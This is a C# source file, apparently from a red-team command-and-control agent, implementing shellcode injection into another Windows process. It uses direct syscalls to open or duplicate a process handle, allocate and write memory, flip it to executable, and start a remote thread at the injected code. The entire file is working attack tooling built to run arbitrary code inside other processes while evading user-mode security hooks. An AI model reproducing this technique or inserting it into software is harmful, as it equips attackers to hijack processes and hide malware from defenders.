using System;
using System.Runtime.InteropServices;
using ApolloInterop.Classes.Core;
using ApolloInterop.Interfaces;
using Injection.Shared;

namespace Injection.Techniques.Syscall_x64
{
    public class NtCreateThreadEx : InjectionTechnique
    {
        private delegate uint NtOpenProcessDelegate(
            ref IntPtr hProcess,
            Win32.ACCESS_MASK dwDesiredAccess,
            ref Win32.OBJECT_ATTRIBUTES ObjectAttributes,
            ref Win32.CLIENT_ID ClientId);

        private delegate uint NtDuplicateObjectDelegate(
            IntPtr hSourceProcessHandle,
            IntPtr hSourceHandle,
            IntPtr hTargetProcessHandle,
            out IntPtr hTargetHandle,
            Win32.ACCESS_MASK dwDesiredAccess,
            bool bInheritHandle,
            ulong dwOptions);

        private delegate uint NtCloseDelegate(IntPtr hObject);

        private delegate uint NtAllocateVirtualMemoryDelegate(
            IntPtr hProcess,
            ref IntPtr lpBaseAddress,
            IntPtr ZeroBits,
            ref UIntPtr RegionSize,
            Win32.AllocationType AllocationType,
            Win32.MemoryProtection Protect);

        private delegate uint NtProtectVirtualMemoryDelegate(
            IntPtr hProcess,
            ref IntPtr lpBaseAddress,
            ref uint dwLength,
            Win32.MemoryProtection dwDesiredAccess,
            out Win32.MemoryProtection dwOldProtect);

        private delegate uint NtWriteVirtualMemoryDelegate(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            byte[] lpBuffer,
            uint dwLength,
            out uint dwBytesWritten);

        private delegate uint NtCreateThreadExDelegate(
            out IntPtr hThread,
            Win32.ACCESS_MASK dwDesiredAccess,
            IntPtr lpThreadAttributes,
            IntPtr hProcess,
            IntPtr lpStartAddress,
            IntPtr lpParameter,
            bool bCreateSuspended,
            uint StackZeroBits,
            uint SizeOfStackCommit,
            uint SizeOfStackReserve,
            IntPtr lpBuffer);


        private NtOpenProcessDelegate _ntOpenProcess;
        private NtCloseDelegate _ntClose;
        private NtDuplicateObjectDelegate _ntDuplicateObject;
        private NtAllocateVirtualMemoryDelegate _pNtAllocateVirtualMemory;
        private NtProtectVirtualMemoryDelegate _pNtProtectVirtualMemory;
        private NtWriteVirtualMemoryDelegate _pNtWriteVirtualMemory;
        private NtCreateThreadExDelegate _pNtCreateThreadEx;

        public NtCreateThreadEx(IAgent agent, byte[] code, int pid)
        {
            _code = code;
            _processId = pid;
            _agent = agent;
            Setup(_agent);
            _hProcess = IntPtr.Zero;
            Win32.OBJECT_ATTRIBUTES oa = new Win32.OBJECT_ATTRIBUTES();
            Win32.CLIENT_ID clientId = new Win32.CLIENT_ID()
            {
                UniqueProcess = (IntPtr)_processId
            };
            var ntStatus = _ntOpenProcess(
                ref _hProcess,
                Win32.ACCESS_MASK.MAXIMUM_ALLOWED,
                ref oa,
                ref clientId);
            if (ntStatus != 0)
            {
                throw new Exception("Failed to open handle process.");
            }
        }

        public NtCreateThreadEx(IAgent agent, byte[] code, IntPtr hProcess)
        {
            _code = code;
            _agent = agent;
            Setup(agent);
            var ntStatus = _ntDuplicateObject(
                System.Diagnostics.Process.GetCurrentProcess().Handle,
                hProcess,
                hProcess,
                out _hProcess,
                Win32.ACCESS_MASK.MAXIMUM_ALLOWED,
                false,
                0);
            if (ntStatus != 0)
            {
                throw new Exception("Failed to duplicate handle.");
            }
        }

        private void Setup(IAgent agent)
        {
            if (IntPtr.Size != 8)
            {
                throw new Exception("Must be running in a 64-bit process.");
            }

            ISyscallResolver syscall = agent.GetApi().GetSyscallResolver();
            if (!syscall.IsAvailable)
            {
                throw new Exception("Syscall resolver is not available on this platform.");
            }

            try
            {
                _ntOpenProcess = syscall.GetSyscall<NtOpenProcessDelegate>("NtOpenProcess");
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to get function pointer for NtOpenProcess", ex);
            }

            try
            {
                _ntClose = syscall.GetSyscall<NtCloseDelegate>("NtClose");
                _pCloseHandle = Marshal.GetDelegateForFunctionPointer(
                    Marshal.GetFunctionPointerForDelegate(_ntClose), typeof(CloseHandle)) as CloseHandle;
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to get function pointer for NtClose", ex);
            }

            try
            {
                _ntDuplicateObject = syscall.GetSyscall<NtDuplicateObjectDelegate>("NtDuplicateObject");
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to get function pointer for NtDuplicateObject", ex);
            }

            try
            {
                _pNtAllocateVirtualMemory = syscall.GetSyscall<NtAllocateVirtualMemoryDelegate>("NtAllocateVirtualMemory");
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to get function pointer for NtAllocateVirtualMemory", ex);
            }

            try
            {
                _pNtProtectVirtualMemory = syscall.GetSyscall<NtProtectVirtualMemoryDelegate>("NtProtectVirtualMemory");
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to get function pointer for NtProtectVirtualMemory", ex);
            }

            try
            {
                _pNtCreateThreadEx = syscall.GetSyscall<NtCreateThreadExDelegate>("NtCreateThreadEx");
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to get function pointer for NtCreateThreadEx", ex);
            }

            try
            {
                _pNtWriteVirtualMemory = syscall.GetSyscall<NtWriteVirtualMemoryDelegate>("NtWriteVirtualMemory");
            }
            catch (Exception ex)
            {
                throw new Exception("Failed to resolve function pointer for NtWriteVirtualMemory", ex);
            }
        }

        public override bool Inject(string arguments = "")
        {
            IntPtr pMemoryAllocation = new IntPtr();
            UIntPtr pAllocationSize = new UIntPtr(Convert.ToUInt64(_code.Length));
            Win32.AllocationType allocationType = Win32.AllocationType.Commit | Win32.AllocationType.Reserve;
            Win32.MemoryProtection protection = Win32.MemoryProtection.ReadWrite;
            uint codeLen = (uint)_code.Length;
            try
            {
                uint ntStatus = _pNtAllocateVirtualMemory(
                    _hProcess,
                    ref pMemoryAllocation,
                    IntPtr.Zero,
                    ref pAllocationSize,
                    allocationType,
                    protection);
                if (ntStatus != 0)
                {
                    throw new Exception("Failed to allocate memory for code");
                }

                ntStatus = _pNtWriteVirtualMemory(
                    _hProcess,
                    pMemoryAllocation,
                    _code,
                    codeLen,
                    out uint bytesWritten);

                ntStatus = _pNtProtectVirtualMemory(
                    _hProcess,
                    ref pMemoryAllocation,
                    ref codeLen,
                    Win32.MemoryProtection.ExecuteRead,
                    out Win32.MemoryProtection _);
                if (ntStatus != 0)
                {
                    throw new Exception("Failed to set memory protection");
                }

                IntPtr hThread = new IntPtr(0);
                Win32.ACCESS_MASK dwDesiredAccess =
                    Win32.ACCESS_MASK.SPECIFIC_RIGHTS_ALL | Win32.ACCESS_MASK.STANDARD_RIGHTS_ALL;
                IntPtr pObjectAttributes = new IntPtr(0);
                IntPtr lpParameter = new IntPtr(0);
                bool bCreateSuspended = false;
                uint stackZeroBits = 0;
                uint sizeOfStackCommit = 0xFFFF;
                uint sizeOfStackReserve = 0xFFFF;
                IntPtr pBytesBuffer = new IntPtr(0);

                ntStatus = _pNtCreateThreadEx(
                    out hThread,
                    dwDesiredAccess,
                    pObjectAttributes,
                    _hProcess,
                    pMemoryAllocation,
                    lpParameter,
                    bCreateSuspended,
                    stackZeroBits,
                    sizeOfStackCommit,
                    sizeOfStackReserve,
                    pBytesBuffer);
                if (ntStatus != 0)
                {
                    throw new Exception("Failed to create thread");
                }
            }
            catch
            {
                return false;
            }

            return true;
        }
    }
}
